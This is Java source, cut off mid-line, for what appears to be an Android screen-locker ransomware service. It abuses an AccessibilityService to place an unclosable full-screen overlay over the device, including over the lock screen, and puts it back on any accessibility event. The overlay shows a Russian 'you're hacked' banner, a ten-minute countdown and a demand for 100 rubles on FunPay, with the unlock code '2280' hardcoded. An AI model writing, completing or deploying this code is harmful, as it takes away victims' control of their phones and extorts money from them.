package com.example.locker;

import android.accessibilityservice.AccessibilityService;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.content.Context;
import android.graphics.PixelFormat;
import android.graphics.Typeface;
import android.os.Build;
import android.os.Handler;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.view.Gravity;
import android.view.View;
import android.view.WindowManager;
import android.view.accessibility.AccessibilityEvent;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.TextView;
import android.widget.Toast;

import java.util.Random;

public class LockerService extends AccessibilityService {
    public static String password = "2280";
    public static boolean isLocked = false;
    public static LockerService instance;
    private WindowManager windowManager;
    private View lockView;
    private Vibrator vibrator;

    private Handler timerHandler = new Handler();
    private Handler bombHandler = new Handler();
    private int timeLeft = 600;
    private TextView timerText;
    private Button btnEmergency;
    private TextView errorText;
    private int bombStep = 0;
    private Random random = new Random();

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        instance = this;
        windowManager = (WindowManager) getSystemService(Context.WINDOW_SERVICE);
        vibrator = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);
    }

    public void showLockNow() {
        if (lockView == null) {
            showLockOverlay();
        }
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (isLocked && lockView == null) {
            showLockOverlay();
        }
    }

    private void showLockOverlay() {
        if (lockView != null) return;

        int windowType;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            windowType = WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY;
        } else {
            windowType = WindowManager.LayoutParams.TYPE_SYSTEM_ERROR;
        }

        WindowManager.LayoutParams params = new WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                windowType,
                WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN |
                WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON |
                WindowManager.LayoutParams.FLAG_FULLSCREEN |
                WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED |
                WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD |
                WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON,
                PixelFormat.TRANSLUCENT);

        params.gravity = Gravity.TOP | Gravity.START;

        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setBackgroundColor(0xFF000000);
        layout.setPadding(60, 100, 60, 60);
        layout.setGravity(Gravity.CENTER_HORIZONTAL);

        TextView title = new TextView(this);
        title.setText("ХА-ХА, ТЫ ВЗЛОМАН!");
        title.setTextSize(30);
        title.setTextColor(0xFFFF0000);
        title.setGravity(Gravity.CENTER);
        title.setPadding(0, 0, 0, 30);

        timerText = new TextView(this);
        timerText.setText("00:10:00");
        timerText.setTextSize(40);
        timerText.setTextColor(0xFFFF0000);
        timerText.setTypeface(null, Typeface.BOLD);
        timerText.setGravity(Gravity.CENTER);
        timerText.setPadding(0, 0, 0, 30);

        TextView ransomText = new TextView(this);
        ransomText.setText("Оплати 100 рублей на FunPay.\nКод придет после оплаты.");
        ransomText.setTextSize(18);
        ransomText.setTextColor(0xFFFFFFFF);
        ransomText.setGravity(Gravity.CENTER);
        ransomText.setPadding(0, 0, 0, 50);

        EditText input = new EditText(this);
        input.setHint("Введи код");
        input.setTextColor(0xFFFFFFFF);
        input.setHintTextColor(0xFFAAAAAA);
        input.setGravity(Gravity.CENTER);
        input.setTextSize(20);
        input.setInputType(android.text.InputType.TYPE_CLASS_NUMBER);

        errorText = new TextView(this);
        errorText.setText("Неправильный код!");
        errorText.setTextSize(18);
        errorText.setTextColor(0xFFFF0000);
        errorText.setGravity(Gravity.CENTER);
        errorText.setPadding(0, 10, 0, 10);
        errorText.setVisibility(View.GONE);

        Button btn = new Button(this);
        btn.setText("РАЗБЛОКИРОВАТЬ");
        btn.setTextSize(18);

        btnEmergency = new Button(this);
        btnEmergency.setText("АВАРИЙНОЕ ОТКЛЮЧЕНИЕ");
        btnEmergency.setTextSize(12);
        btnEmergency.setTextColor(0xFFFFFFFF);
        btnEmergency.setBackgroundColor(0xFF444444);
        btnEmergency.setGravity(Gravity.LEFT);
        btnEmergency.setVisibility(View.G
